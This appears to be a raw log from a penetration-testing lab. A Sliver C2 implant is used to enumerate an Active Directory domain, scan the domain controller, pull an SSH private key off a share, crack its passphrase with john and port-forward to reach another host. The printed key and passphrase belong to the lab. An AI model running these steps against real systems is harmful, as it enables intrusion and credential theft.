[*] Active session BLUSHING_ERROR (1e1cf5b6-04b1-42d3-bda7-3fdce60713e0)

[*] Output:
file01\admin1

 ID         Name             Transport   Hostname   Username             Operating System   Last Check-In   Next Check-In 
========== ================ =========== ========== ==================== ================== =============== ===============
 c2bc9d9f   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      1m27s           16s           
 7f369ddc   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      59s             25s           
 f9359c28   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      48s             20s           
 b6c9c08a   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      17s             1m0s          
 32980854   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith   windows/amd64      13s             57s           
 6b4df07e   BLUSHING_ERROR   mtls        File01     <err>                windows/amd64      11s             1m8s          

sliver (BLUSHING_ERROR) > 
sliver (BLUSHING_ERROR) > getprivs

Privilege Information for puppet-update.exe (PID: 3156)
-------------------------------------------------------

Process Integrity Level: Medium

Name                          	Description                    	Attributes
====                          	===========                    	==========
SeChangeNotifyPrivilege       	Bypass traverse checking       	Enabled, Enabled by Default
SeIncreaseWorkingSetPrivilege 	Increase a process working set 	Disabled

sliver (BLUSHING_ERROR) > execute -o -- whoami /all

[*] Output:

User Name     SID                                          
============= =============================================
file01\admin1 S-1-5-21-2946821189-2073930159-359736154-1006

Group Name                                                    Type             SID          Attributes                                        
============================================================= ================ ============ ==================================================
Everyone                                                      Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account and member of Administrators group Well-known group S-1-5-114    Group used for deny only                          
BUILTIN\Administrators                                        Alias            S-1-5-32-544 Group used for deny only                          
BUILTIN\Users                                                 Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE                                      Well-known group S-1-5-4      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                                                 Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users                              Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization                                Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account                                    Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                                         Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication                              Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level                        Label            S-1-16-8192                                                    

Kerberos support for Dynamic Access Control on this device has been disabled.

```jsx
…/prolab/Puppet ❯ cat \\\\dc01.puppet.vl\\it\\.ssh\\ed25519
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAACmFlczI1Ni1jdHIAAAAGYmNyeXB0AAAAGAAAABCxU1nCO+
dxhZAm1G/jjp8uAAAAEAAAAAEAAAAzAAAAC3NzaC1lZDI1NTE5AAAAIIDS4W6uOArXO9Sk
20zh7L7wAhVJXtBJlE81UZTrWNTvAAAAoAm6ALXYxUJivwEDEI5cL8eFm4UGvFjhMAYqXn
pmETEzfyoxkL7fiuwF6CVpSH/4lwaeavmsI4aQB8qP4pF3G2RhDwQ6fshuYNnSM5e+S9iX
W4QeIL3Z2pc8vL0SlOmm53EBi/QEKJxLv7uc3L9RfSjjE0gSz6aE40XJpMTueru2aQ4lXR
aFFgi5jnR/2k47UA/O8iU/Oqgr55msmRxU1QU=
-----END OPENSSH PRIVATE KEY-----
                                                                                                                 
…/prolab/Puppet ❯ mv \\\\dc01.puppet.vl\\it\\.ssh\\ed25519 ssh.key
                                                                                                                 
…/prolab/Puppet ❯ ssh2john ssh.key > key.hash
                                                                                                                 
…/prolab/Puppet ❯ cat key.hash                             
ssh.key:$sshng$6$16$b15359c23be771859026d46fe38e9f2e$290$6f70656e7373682d6b65792d7631000000000a6165733235362d637472000000066263727970740000001800000010b15359c23be771859026d46fe38e9f2e0000001000000001000000330000000b7373682d656432353531390000002080d2e16eae380ad73bd4a4db4ce1ecbef00215495ed049944f355194eb58d4ef000000a009ba00b5d8c54262bf0103108e5c2fc7859b8506bc58e130062a5e7a661131337f2a3190bedf8aec05e82569487ff897069e6af9ac23869007ca8fe291771b64610f043a7ec86e60d9d23397be4bd8975b841e20bdd9da973cbcbd1294e9a6e771018bf404289c4bbfbb9cdcbf517d28e3134812cfa684e345c9a4c4ee7abbb6690e255d16851608b98e747fda4e3b500fcef2253f3aa82be799ac991c54d505$16$130
                                                                                                                 
…/prolab/Puppet ❯ john ssh.key --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
No password hashes loaded (see FAQ)
                                                                                                                 
…/prolab/Puppet ❯ john key.hash --wordlist=/usr/share/wordlists/rockyou.txt 
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 2 for all loaded hashes
Cost 2 (iteration count) is 16 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
puppet           (ssh.key)     
1g 0:00:06:21 DONE (2026-09-30 02:26) 0.002618g/s 21.53p/s 21.53c/s 21.53C/s total90..flopsy
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
                                                                                                                 
…/prolab/Puppet ❯ nano johncreak
                                                                                                                 
…/prolab/Puppet ❯ john --show key.hash    
ssh.key:puppet

1 password hash cracked, 0 left
                                                                                                                 
…/prolab/Puppet ❯ nmap -sV -Pn 172.16.40.5
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-30 02:33 -0400

                                                                                                                 
…/prolab/Puppet ✗ nmap -Pn -sV 172.16.40.5
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-30 02:34 -0400
Nmap scan report for 172.16.40.5
Host is up.
All 1000 scanned ports on 172.16.40.5 are in ignored states.
Not shown: 1000 filtered tcp ports (no-response)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 201.99 seconds
                                                                                                                 
…/prolab/Puppet ❯ ssh -i ssh.key -p 2222 "svc_puppet_lin_t1@puppet.vl"@127.0.0.1 
^C
                                                                                                                 
…/prolab/Puppet ✗ nmap -Pn -p 2222 127.0.0.1                                    
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-30 02:42 -0400
Nmap scan report for localhost (127.0.0.1)
Host is up (0.000065s latency).

PORT     STATE SERVICE
2222/tcp open  EtherNetIP-1

Nmap done: 1 IP address (1 host up) scanned in 0.08 seconds
                                                                                                                 
…/prolab/Puppet ❯ nmap -Pn -p- 127.0.0.1
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-30 02:42 -0400
Nmap scan report for localhost (127.0.0.1)
Host is up (0.0000050s latency).
Not shown: 65534 closed tcp ports (reset)
PORT     STATE SERVICE
2222/tcp open  EtherNetIP-1

Nmap done: 1 IP address (1 host up) scanned in 0.81 seconds
                                                                                                                 
…/prolab/Puppet ❯ ssh -i ssh.key -p 2222 "svc_puppet_lin_t1@puppet.vl"@127.0.0.1
kex_exchange_identification: read: Connection reset by peer
Connection reset by 127.0.0.1 port 2222
                                                                                                                 
…/prolab/Puppet ✗ ssh -i ssh.key -p 2222 "svc_puppet_win_t1@puppet.vl"@127.0.0.1
kex_exchange_identification: read: Connection reset by peer
Connection reset by 127.0.0.1 port 2222
                                                                                                                 
…/prolab/Puppet ✗ 
```

sliver (BLUSHING_ERROR) > execute -o -- powershell.exe -NoProfile -Command "$ports=53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389; foreach($p in $ports){$c=[Net.Sockets.TcpClient]::new(); $ok=$c.ConnectAsync('172.16.40.5',$p).Wait(500); if($ok -and $c.Connected){Write-Output \"$p OPEN\"}; $c.Dispose()}"

 ⠋  Executing powershell.exe -NoProfile -Command $ports=53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389; foreach($p in $ports){$c=[Net.Sockets.TcpClient]::new(); $ok=$c.ConnectAsync('172.16.40.5',$p).Wait(500); if( ⠙  Executing powershell.exe -NoProfile -Command $ports=53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389; foreach($p in $ports){$c=[Net.Sockets.TcpClient]::new(); $ok=$c.ConnectAsync('172.16.40.5',$p).Wait(500); if( ⠹  Executing powershell.exe -NoProfile -Command $ports=53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389; foreach($p in $ports){$c=[Net.Sockets.TcpClient]::new(); $ok=$c.ConnectAsync('172.16.40.5',$p).Wait(500); if( ⠸  Executing powershell.exe -NoProfile -Command $ports=53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389; foreach($p in $ports){$c=[Net.Sockets.TcpClient]::new(); $ok=$c.ConnectAsync('172.16.40.5',$p).Wait(500); if( ⠼  Executing powershell.exe -NoProfile -Command $ports=53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389; foreach($p in $ports){$c=[Net.Sockets.TcpClient]::new(); $ok=$c.ConnectAsync('172.16.40.5',$p).Wait(500); if( ⠴  Executing powershell.exe -NoProfile -Command $ports=53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389; foreach($p in $ports){$c=[Net.Sockets.TcpClient]::new(); $ok=$c.ConnectAsync('172.16.40.5',$p).Wait(500); if( ⠦  Executing powershell.exe -NoProfile -Command $ports=53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389; foreach($p in $ports){$c=[Net.Sockets.TcpClient]::new(); $ok=$c.ConnectAsync('172.16.40.5',$p).Wait(500); if( ⠧  Executing powershell.exe -NoProfile -Command $ports=53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389; foreach($p in $ports){$c=[Net.Sockets.TcpClient]::new(); $ok=$c.ConnectAsync('172.16.40.5',$p).Wait(500); if( ⠇  Executing powershell.exe -NoProfile -Command $ports=53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389; foreach($p in $ports){$c=[Net.Sockets.TcpClient]::new(); $ok=$c.ConnectAsync('172.16.40.5',$p).Wait(500); if([*] Output:
53 OPEN
88 OPEN
135 OPEN
139 OPEN
389 OPEN
445 OPEN
464 OPEN
636 OPEN
3268 OPEN
3269 OPEN
3389 OPEN
5985 OPEN
9389 OPEN

sliver (BLUSHING_ERROR) > execute -o -- cmd.exe /c "net view \\dc01.puppet.vl"

[*] Output:
[*] Stderr:
System error 1702 has occurred.

The binding handle is invalid.

[!] Exited with status 2!

sliver (BLUSHING_ERROR) > execute -o -- nltest /dsgetdc:puppet.vl

[*] Output:
           DC: \\DC01.puppet.vl
      Address: \\172.16.40.5
     Dom Guid: 717c729c-4900-4973-917d-55337baaa52b
     Dom Name: puppet.vl
  Forest Name: puppet.vl
 Dc Site Name: Default-First-Site-Name
Our Site Name: Default-First-Site-Name
        Flags: PDC GC DS LDAP KDC TIMESERV GTIMESERV WRITABLE DNS_DC DNS_DOMAIN DNS_FOREST CLOSE_SITE FULL_SECRET WS DS_8 DS_9 DS_10 KEYLIST
The command completed successfully

sliver (BLUSHING_ERROR) > execute -o -- cmd.exe /c "net group /domain"

Group Accounts for \\DC01.puppet.vl

-------------------------------------------------------------------------------
*admins_t0
*admins_t1
*Cloneable Domain Controllers
*DnsUpdateProxy
*Domain Admins
*Domain Computers
*Domain Controllers
*Domain Guests
*Domain Users
*employees
*Enterprise Admins
*Enterprise Key Admins
*Enterprise Read-only Domain Controllers
*Group Policy Creator Owners
*Key Admins
*Protected Users
*Read-only Domain Controllers
*Schema Admins
The command completed successfully.

sliver (BLUSHING_ERROR) > net user /domain
error: unknown command, try 'help'
sliver (BLUSHING_ERROR) > execute -o -- cmd.exe /c "net user /domain"

-------------------------------------------------------------------------------
Administrator            Alan.Carr                Beth.Fletcher            
Brenda.Nicholls          Bruce.Smith              Callum.Barber            
Chloe.Powell             Damien.Brown             Elaine.Wilson            
Francis.Payne            George.Smith             Guest                    
Hannah.Begum             Joanne.Morris            Judith.Burton            
June.Lewis               Kelly.Rowe               krbtgt                   
Leigh.Coates             Leigh.Hamilton           Leonard.Woods            
Paige.Jones              Pamela.Oliver            Phillip.Rowe             
Richard.Buckley          root                     Simon.Parkes             
Stanley.White            svc_puppet_lin_t1        svc_puppet_win_t0        
svc_puppet_win_t1        Tracy.Roberts            
The command completed successfully.

```jsx
…/prolab/Puppet ❯ mv '\\dc01.puppet.vl\it\.ssh\ed25519' ed25519                                
                                                                                                                 
…/prolab/Puppet ❯ sudo chmod 600 ed25519                                                       
[sudo] password for neo: 
                                                                                                                 
…/prolab/Puppet ❯ ssh -i ed25519 -p 2222 "svc_puppet_lin_t1@puppet.vl"@127.0.0.1
The authenticity of host '[127.0.0.1]:2222 ([127.0.0.1]:2222)' can't be established.
ED25519 key fingerprint is: SHA256:i9tMA6FNxAdTs8Lzmp6yEKKJG6Hndq4/JLGf05lOBMs
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:1: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[127.0.0.1]:2222' (ED25519) to the list of known hosts.
Connection closed by 127.0.0.1 port 2222
                                                                                                                 
…/prolab/Puppet ✗ ssh -i ed25519 -p 2222 "svc_puppet_lin_t1@puppet.vl"@127.0.0.1
Load key "ed25519": error in libcrypto: unsupported
svc_puppet_lin_t1@puppet.vl@127.0.0.1's password: 
Permission denied, please try again.
svc_puppet_lin_t1@puppet.vl@127.0.0.1's password: 
Permission denied, please try again.
svc_puppet_lin_t1@puppet.vl@127.0.0.1's password: 
svc_puppet_lin_t1@puppet.vl@127.0.0.1: Permission denied (publickey,password).
                                                                                                                 
…/prolab/Puppet ✗ cat ed25519             
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAACmFlczI1Ni1jdHIAAAAGYmNyeXB0AAAAGAAAABCxU1nCO+
dxhZAm1G/jjp8uAAAAEAAAAAEAAAAzAAAAC3NzaC1lZDI1NTE5AAAAIIDS4W6uOArXO9Sk
20zh7L7wAhVJXtBJlE81UZTrWNTvAAAAoAm6ALXYxUJivwEDEI5cL8eFm4UGvFjhMAYqXn
pmETEzfyoxkL7fiuwF6CVpSH/4lwaeavmsI4aQB8qP4pF3G2RhDwQ6fshuYNnSM5e+S9iX
W4QeIL3Z2pc8vL0SlOmm53EBi/QEKJxLv7uc3L9RfSjjE0gSz6aE40XJpMTueru2aQ4lXR
aFFgi5jnR/2k47UA/O8iU/Oqgr55msmRxU1QU=
-----END OPENSSH PRIVATE KEY-----
                                                                                                                 
…/prolab/Puppet ❯ sed -i 's/\r$//' ed25519 && chmod 600 ed25519 && ssh-keygen -y -f ed25519 >/tmp/ed25519.pub
Enter passphrase for "ed25519": 
                                                                                                                 
…/prolab/Puppet ❯ ls
 20260929003322_puppet-bh       command2             ntuser.dat          sliver-client_linux
 20260929003322_puppet-bh.zip   command-sli          PrivescCheck.ps1    ssh.key
 31337-openssl                  CVE-2021-1675.ps1    puppet_ed25519      ssh_lf.key
 admin                          ed25519              red_127.0.0.1.cfg  'upload e c temp SspiUacBypass.txt'
 admin-1                        hashfromadminadmin   rustscan-port       winpeas.txt
 admin-admin                    johncreak            SharpHound.exe
 command1                       key.hash             sharpsh
                                                                                                                 
…/prolab/Puppet ❯ cat puppet_ed25519 
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAACmFlczI1Ni1jdHIAAAAGYmNyeXB0AAAAGAAAABCxU1nCO+
dxhZAm1G/jjp8uAAAAEAAAAAEAAAAzAAAAC3NzaC1lZDI1NTE5AAAAIIDS4W6uOArXO9Sk
20zh7L7wAhVJXtBJlE81UZTrWNTvAAAAoAm6ALXYxUJivwEDEI5cL8eFm4UGvFjhMAYqXn
pmETEzfyoxkL7fiuwF6CVpSH/4lwaeavmsI4aQB8qP4pF3G2RhDwQ6fshuYNnSM5e+S9iX
W4QeIL3Z2pc8vL0SlOmm53EBi/QEKJxLv7uc3L9RfSjjE0gSz6aE40XJpMTueru2aQ4lXR
aFFgi5jnR/2k47UA/O8iU/Oqgr55msmRxU1QU=
-----END OPENSSH PRIVATE KEY-----
                                                                                                                 
…/prolab/Puppet ❯ cat /tmp/ed25519.pub 
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIDS4W6uOArXO9Sk20zh7L7wAhVJXtBJlE81UZTrWNTv xct@offensive-ops
                   
```

```jsx
sliver (BLUSHING_ERROR) > execute -o -- arp -a

Interface: 172.16.40.50 --- 0x3
  Internet Address      Physical Address      Type
  172.16.40.5           a2-de-ad-8f-19-ce     dynamic   
  172.16.40.200         a2-de-ad-ee-33-93     dynamic   
  172.16.40.255         ff-ff-ff-ff-ff-ff     static    
  224.0.0.22            01-00-5e-00-00-16     static    
  224.0.0.251           01-00-5e-00-00-fb     static    
  224.0.0.252           01-00-5e-00-00-fc     static    

sliver (BLUSHING_ERROR) > sa-netshares  dc01

[!] Call extension error: rpc error: code = Unknown desc = The parameter is incorrect.

sliver (BLUSHING_ERROR) > download \\\\dc01.puppet.vl\\it\\.ssh\\ed25519

[*] Wrote 472 bytes (1 file successfully, 0 files unsuccessfully) to /home/neo/pro/htb/prolab/Puppet/\\dc01.puppet.vl\it\.ssh\ed25519

sliver (BLUSHING_ERROR) > portfwd add --bind 2222 -r 172.16.40.200:22

[*] Port forwarding 127.0.0.1:2222 -> 172.16.40.200:22

```jsx
                                                                                                                 
…/prolab/Puppet ✗ ssh -vvv \
  -o PreferredAuthentications=publickey \
  -o PasswordAuthentication=no \
  -o IdentitiesOnly=yes \
  -i ./ed25519 \
  -p 2222 \
  -l 'svc_puppet_lin_t1@puppet.vl' \
  127.0.0.1
debug1: OpenSSH_10.3p1 Debian-4, OpenSSL 3.6.3 9 Jun 2026
debug3: Running on Linux 6.19.14+kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 6.19.14-1+kali1 (2026-05-05) x86_64
debug3: Started with: ssh -vvv -o PreferredAuthentications=publickey -o PasswordAuthentication=no -o IdentitiesOnly=yes -i ./ed25519 -p 2222 -l svc_puppet_lin_t1@puppet.vl 127.0.0.1
debug1: Reading configuration data /etc/ssh/ssh_config
debug3: /etc/ssh/ssh_config line 19: Including file /etc/ssh/ssh_config.d/20-systemd-ssh-proxy.conf depth 0
debug1: Reading configuration data /etc/ssh/ssh_config.d/20-systemd-ssh-proxy.conf
debug1: /etc/ssh/ssh_config line 21: Applying options for *
debug2: resolve_canonicalize: hostname 127.0.0.1 is address
debug3: expanded UserKnownHostsFile '~/.ssh/known_hosts' -> '/home/neo/.ssh/known_hosts'
debug3: expanded UserKnownHostsFile '~/.ssh/known_hosts2' -> '/home/neo/.ssh/known_hosts2'
debug3: channel_clear_timeouts: clearing
debug3: ssh_connect_direct: entering
debug1: Connecting to 127.0.0.1 [127.0.0.1] port 2222.
debug3: set_sock_tos: set socket 3 IP_TOS 0xb8
debug1: Connection established.
debug1: loaded pubkey from ./ed25519: ED25519 SHA256:MRGg+7Yuv9V3iIge9zYv+Z2Vf/pn4UIe4QnJNvEFSGw
debug1: identity file ./ed25519 type 2
debug1: no identity pubkey loaded from ./ed25519
debug1: Local version string SSH-2.0-OpenSSH_10.3p1 Debian-4
debug1: Remote protocol version 2.0, remote software version OpenSSH_8.9p1 Ubuntu-3ubuntu0.11
debug1: compat_banner: match: OpenSSH_8.9p1 Ubuntu-3ubuntu0.11 pat OpenSSH* compat 0x04000000
debug2: fd 3 setting O_NONBLOCK
debug1: Authenticating to 127.0.0.1:2222 as 'svc_puppet_lin_t1@puppet.vl'
debug3: put_host_port: [127.0.0.1]:2222
debug3: record_hostkey: found key type ED25519 in file /home/neo/.ssh/known_hosts:2
debug3: load_hostkeys_file: loaded 1 keys from [127.0.0.1]:2222
debug1: load_hostkeys: fopen /home/neo/.ssh/known_hosts2: No such file or directory
debug1: load_hostkeys: fopen /etc/ssh/ssh_known_hosts: No such file or directory
debug1: load_hostkeys: fopen /etc/ssh/ssh_known_hosts2: No such file or directory
debug3: order_hostkeyalgs: have matching best-preference key type ssh-ed25519-cert-v01@openssh.com, using HostkeyAlgorithms verbatim
debug3: send packet: type 20
debug1: SSH2_MSG_KEXINIT sent
debug3: receive packet: type 20
debug1: SSH2_MSG_KEXINIT received
debug2: local client KEXINIT proposal
debug2: KEX algorithms: mlkem768x25519-sha256,sntrup761x25519-sha512,sntrup761x25519-sha512@openssh.com,curve25519-sha256,curve25519-sha256@libssh.org,ecdh-sha2-nistp256,ecdh-sha2-nistp384,ecdh-sha2-nistp521,diffie-hellman-group-exchange-sha256,diffie-hellman-group16-sha512,diffie-hellman-group18-sha512,diffie-hellman-group14-sha256,ext-info-c,kex-strict-c-v00@openssh.com
debug2: host key algorithms: ssh-ed25519-cert-v01@openssh.com,ecdsa-sha2-nistp256-cert-v01@openssh.com,ecdsa-sha2-nistp384-cert-v01@openssh.com,ecdsa-sha2-nistp521-cert-v01@openssh.com,sk-ssh-ed25519-cert-v01@openssh.com,sk-ecdsa-sha2-nistp256-cert-v01@openssh.com,webauthn-sk-ecdsa-sha2-nistp256-cert-v01@openssh.com,rsa-sha2-512-cert-v01@openssh.com,rsa-sha2-256-cert-v01@openssh.com,ssh-ed25519,ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,ecdsa-sha2-nistp521,sk-ssh-ed25519@openssh.com,sk-ecdsa-sha2-nistp256@openssh.com,webauthn-sk-ecdsa-sha2-nistp256@openssh.com,rsa-sha2-512,rsa-sha2-256
debug2: ciphers ctos: chacha20-poly1305@openssh.com,aes128-gcm@openssh.com,aes256-gcm@openssh.com,aes128-ctr,aes192-ctr,aes256-ctr
debug2: ciphers stoc: chacha20-poly1305@openssh.com,aes128-gcm@openssh.com,aes256-gcm@openssh.com,aes128-ctr,aes192-ctr,aes256-ctr
debug2: MACs ctos: umac-64-etm@openssh.com,umac-128-etm@openssh.com,hmac-sha2-256-etm@openssh.com,hmac-sha2-512-etm@openssh.com,hmac-sha1-etm@openssh.com,umac-64@openssh.com,umac-128@openssh.com,hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: MACs stoc: umac-64-etm@openssh.com,umac-128-etm@openssh.com,hmac-sha2-256-etm@openssh.com,hmac-sha2-512-etm@openssh.com,hmac-sha1-etm@openssh.com,umac-64@openssh.com,umac-128@openssh.com,hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: compression ctos: none,zlib@openssh.com
debug2: compression stoc: none,zlib@openssh.com
debug2: languages ctos: 
debug2: languages stoc: 
debug2: first_kex_follows 0 
debug2: reserved 0 
debug2: peer server KEXINIT proposal
debug2: KEX algorithms: curve25519-sha256,curve25519-sha256@libssh.org,ecdh-sha2-nistp256,ecdh-sha2-nistp384,ecdh-sha2-nistp521,sntrup761x25519-sha512@openssh.com,diffie-hellman-group-exchange-sha256,diffie-hellman-group16-sha512,diffie-hellman-group18-sha512,diffie-hellman-group14-sha256,kex-strict-s-v00@openssh.com
debug2: host key algorithms: rsa-sha2-512,rsa-sha2-256,ecdsa-sha2-nistp256,ssh-ed25519
debug2: ciphers ctos: chacha20-poly1305@openssh.com,aes128-ctr,aes192-ctr,aes256-ctr,aes128-gcm@openssh.com,aes256-gcm@openssh.com
debug2: ciphers stoc: chacha20-poly1305@openssh.com,aes128-ctr,aes192-ctr,aes256-ctr,aes128-gcm@openssh.com,aes256-gcm@openssh.com
debug2: MACs ctos: umac-64-etm@openssh.com,umac-128-etm@openssh.com,hmac-sha2-256-etm@openssh.com,hmac-sha2-512-etm@openssh.com,hmac-sha1-etm@openssh.com,umac-64@openssh.com,umac-128@openssh.com,hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: MACs stoc: umac-64-etm@openssh.com,umac-128-etm@openssh.com,hmac-sha2-256-etm@openssh.com,hmac-sha2-512-etm@openssh.com,hmac-sha1-etm@openssh.com,umac-64@openssh.com,umac-128@openssh.com,hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: compression ctos: none,zlib@openssh.com
debug2: compression stoc: none,zlib@openssh.com
debug2: languages ctos: 
debug2: languages stoc: 
debug2: first_kex_follows 0 
debug2: reserved 0 
debug3: kex_choose_conf: will use strict KEX ordering
debug1: kex: algorithm: sntrup761x25519-sha512@openssh.com
debug1: kex: host key algorithm: ssh-ed25519
debug1: kex: server->client cipher: chacha20-poly1305@openssh.com MAC: <implicit> compression: none
debug1: kex: client->server cipher: chacha20-poly1305@openssh.com MAC: <implicit> compression: none
debug3: send packet: type 30
debug1: expecting SSH2_MSG_KEX_ECDH_REPLY
debug3: receive packet: type 31
debug1: SSH2_MSG_KEX_ECDH_REPLY received
debug1: Server host key: ssh-ed25519 SHA256:i9tMA6FNxAdTs8Lzmp6yEKKJG6Hndq4/JLGf05lOBMs
debug3: put_host_port: [127.0.0.1]:2222
debug3: put_host_port: [127.0.0.1]:2222
debug3: record_hostkey: found key type ED25519 in file /home/neo/.ssh/known_hosts:2
debug3: load_hostkeys_file: loaded 1 keys from [127.0.0.1]:2222
debug1: load_hostkeys: fopen /home/neo/.ssh/known_hosts2: No such file or directory
debug1: load_hostkeys: fopen /etc/ssh/ssh_known_hosts: No such file or directory
debug1: load_hostkeys: fopen /etc/ssh/ssh_known_hosts2: No such file or directory
debug1: Host '[127.0.0.1]:2222' is known and matches the ED25519 host key.
debug1: Found key in /home/neo/.ssh/known_hosts:2
debug3: send packet: type 21
debug1: ssh_packet_send2_wrapped: resetting send seqnr 3
debug2: ssh_set_newkeys: mode 1
debug1: rekey out after 134217728 blocks
debug1: SSH2_MSG_NEWKEYS sent
debug1: expecting SSH2_MSG_NEWKEYS
debug3: receive packet: type 21
debug1: ssh_packet_read_poll2: resetting read seqnr 3
debug1: SSH2_MSG_NEWKEYS received
debug2: ssh_set_newkeys: mode 0
debug1: rekey in after 134217728 blocks
debug2: KEX algorithms: mlkem768x25519-sha256,sntrup761x25519-sha512,sntrup761x25519-sha512@openssh.com,curve25519-sha256,curve25519-sha256@libssh.org,ecdh-sha2-nistp256,ecdh-sha2-nistp384,ecdh-sha2-nistp521,diffie-hellman-group-exchange-sha256,diffie-hellman-group16-sha512,diffie-hellman-group18-sha512,diffie-hellman-group14-sha256,ext-info-c,kex-strict-c-v00@openssh.com
debug2: host key algorithms: ssh-ed25519-cert-v01@openssh.com,ecdsa-sha2-nistp256-cert-v01@openssh.com,ecdsa-sha2-nistp384-cert-v01@openssh.com,ecdsa-sha2-nistp521-cert-v01@openssh.com,sk-ssh-ed25519-cert-v01@openssh.com,sk-ecdsa-sha2-nistp256-cert-v01@openssh.com,webauthn-sk-ecdsa-sha2-nistp256-cert-v01@openssh.com,rsa-sha2-512-cert-v01@openssh.com,rsa-sha2-256-cert-v01@openssh.com,ssh-ed25519,ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,ecdsa-sha2-nistp521,sk-ssh-ed25519@openssh.com,sk-ecdsa-sha2-nistp256@openssh.com,webauthn-sk-ecdsa-sha2-nistp256@openssh.com,rsa-sha2-512,rsa-sha2-256
debug2: ciphers ctos: chacha20-poly1305@openssh.com,aes128-gcm@openssh.com,aes256-gcm@openssh.com,aes128-ctr,aes192-ctr,aes256-ctr
debug2: ciphers stoc: chacha20-poly1305@openssh.com,aes128-gcm@openssh.com,aes256-gcm@openssh.com,aes128-ctr,aes192-ctr,aes256-ctr
debug2: MACs ctos: umac-64-etm@openssh.com,umac-128-etm@openssh.com,hmac-sha2-256-etm@openssh.com,hmac-sha2-512-etm@openssh.com,hmac-sha1-etm@openssh.com,umac-64@openssh.com,umac-128@openssh.com,hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: MACs stoc: umac-64-etm@openssh.com,umac-128-etm@openssh.com,hmac-sha2-256-etm@openssh.com,hmac-sha2-512-etm@openssh.com,hmac-sha1-etm@openssh.com,umac-64@openssh.com,umac-128@openssh.com,hmac-sha2-256,hmac-sha2-512,hmac-sha1
debug2: compression ctos: none,zlib@openssh.com
debug2: compression stoc: none,zlib@openssh.com
debug2: languages ctos: 
debug2: languages stoc: 
debug2: first_kex_follows 0 
debug2: reserved 0 
debug3: send packet: type 5
debug3: receive packet: type 7
debug1: SSH2_MSG_EXT_INFO received
debug3: kex_input_ext_info: extension server-sig-algs
debug1: kex_ext_info_client_parse: server-sig-algs=<ssh-ed25519,sk-ssh-ed25519@openssh.com,ssh-rsa,rsa-sha2-256,rsa-sha2-512,ssh-dss,ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,ecdsa-sha2-nistp521,sk-ecdsa-sha2-nistp256@openssh.com,webauthn-sk-ecdsa-sha2-nistp256@openssh.com>
debug3: kex_input_ext_info: extension publickey-hostbound@openssh.com
debug1: kex_ext_info_check_ver: publickey-hostbound@openssh.com=<0>
debug3: receive packet: type 6
debug2: service_accept: ssh-userauth
debug1: SSH2_MSG_SERVICE_ACCEPT received
debug3: send packet: type 50
debug3: receive packet: type 51
debug1: Authentications that can continue: publickey,password
debug3: start over, passed a different list publickey,password
debug3: preferred publickey
debug3: authmethod_lookup publickey
debug3: remaining preferred: 
debug3: authmethod_is_enabled publickey
debug1: Next authentication method: publickey
debug3: ssh_get_authentication_socket_path: path '/run/user/1000/gcr/ssh'
debug1: get_agent_identities: bound agent to hostkey
debug1: get_agent_identities: ssh_fetch_identitylist: agent contains no identities
debug1: Will attempt key: ./ed25519 ED25519 SHA256:MRGg+7Yuv9V3iIge9zYv+Z2Vf/pn4UIe4QnJNvEFSGw explicit
debug2: pubkey_prepare: done
